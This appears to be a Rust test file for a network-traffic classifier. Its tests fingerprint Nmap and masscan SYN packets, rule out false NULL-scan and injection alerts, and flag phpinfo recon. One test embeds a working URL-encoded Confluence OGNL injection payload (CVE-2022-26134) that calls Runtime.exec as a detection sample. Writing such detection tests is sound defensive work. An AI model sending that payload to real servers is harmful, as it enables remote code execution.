/// method: ja4db's row for the SYN says Nmap, the IP ID says masscan, and
/// fusion has both and calls it a scanner.
#[test]
fn the_craft_corrects_ja4t_and_fusion_hears_both() {
    let port = 445;
    let seq = 0x0c0f_fee0_u32;
    let ip_id = ((u32::from(SERVER_ADDR) ^ u32::from(port) ^ seq) & 0xffff) as u16;
    let mut syn = segment(port, TcpHeader::SYN, b"", |t| {
        bare(t);
        t.ttl = 241;
        t.window = 1024;
        t.option_order = vec![TcpOptionKind::Mss];
        t.mss = Some(1460);
        t.header.seq = seq;
        t.header.ip_id = Some(ip_id);
    });
    syn.stage_hint = Some(pf_core::Stage::Connect);
    let session = session_of(vec![syn, segment(port, TcpHeader::RST, b"", bare)]);

    let dir = Path::new(env!("CARGO_MANIFEST_DIR")).join("manifests");
    let registry = crate::registry::Registry::load_dir(&dir).unwrap();
    let said: HashMap<String, String> = registry
        .analyze(&session, true, false)
        .into_iter()
        .map(|e| (format!("{}.{}", e.method, e.key), e.value))
        .collect();
    assert_eq!(said.get("ja4t.client").map(String::as_str), Some("Nmap"));
    assert_eq!(said.get("scanner.client").map(String::as_str), Some("masscan"));
    assert_eq!(said.get("fusion.verdict").map(String::as_str), Some("scanner"), "{said:?}");
    assert!(said["fusion.products"].contains("masscan"), "{said:?}");
}

/// A source that fills the TCP fields but not the header (or data from
/// before it had one) leaves the header all zero: those zero flags are not
/// a NULL scan.
#[test]
fn an_unfilled_header_is_not_a_null_scan() {
    let mut syn = segment(80, 0, b"", |t| t.header = TcpHeader::default());
    syn.stage_hint = Some(pf_core::Stage::Connect);
    assert!(run(&session_of(vec![syn])).is_empty());

    // Filled in, but no SYN flag on what the source says is the SYN.
    let mut syn = segment(80, 0, b"", |_| {});
    syn.stage_hint = Some(pf_core::Stage::Connect);
    assert!(run(&session_of(vec![syn])).is_empty());
}

/// Ad-tech cookie-sync links carry unexpanded macros: not an injection.
/// Confluence's OGNL (CVE-2022-26134) is.
#[test]
fn an_ad_macro_is_not_an_expression_injection() {
    let sync = b"GET /upi/pid/NC4WTmcy?redir=http%3A%2F%2Fbeacon.example%2Fu.gif%3Fpuid%3D%24%7BTM_USER_ID%7D HTTP/1.1\r\nHost: x\r\n\r\n";
    assert!(run(&request(80, sync)).is_empty());
    let ognl = b"GET /%24%7B%40java.lang.Runtime%40getRuntime%28%29.exec%28%22id%22%29%7D/ HTTP/1.1\r\nHost: x\r\n\r\n";
    assert_eq!(run(&request(8090, ognl))["activity"], ("injection".into(), Likely));
}

/// Nmap's SYN has masscan's shape but not its TTL: a formula match on it is
/// one in 65,536, so only Likely.
#[test]
fn a_masscan_formula_match_below_ttl_255_is_only_likely() {
    let port = 443;
    let seq = 0x5eed_1234_u32;
    let ip_id = ((u32::from(SERVER_ADDR) ^ u32::from(port) ^ seq) & 0xffff) as u16;
    let said = run(&session_of(vec![segment(port, TcpHeader::SYN, b"", |t| {
        bare(t);
        t.ttl = 51;
        t.window = 1024;
        t.option_order = vec![TcpOptionKind::Mss];
        t.mss = Some(1460);
        t.header.seq = seq;
        t.header.ip_id = Some(ip_id);
    })]));
    assert_eq!(said["client"], ("masscan".into(), Likely));
}

/// phpinfo at the root is recon; an ad server's own info.php is not.
#[test]
fn info_php_only_at_the_root() {
    assert_eq!(run(&request(80, b"GET /info.php HTTP/1.1\r\n\r\n"))["activity"], ("recon".into(), Likely));
    assert!(run(&request(80, b"GET /adserver/info.php?action=STORE HTTP/1.1\r\n\r\n")).is_empty());
}
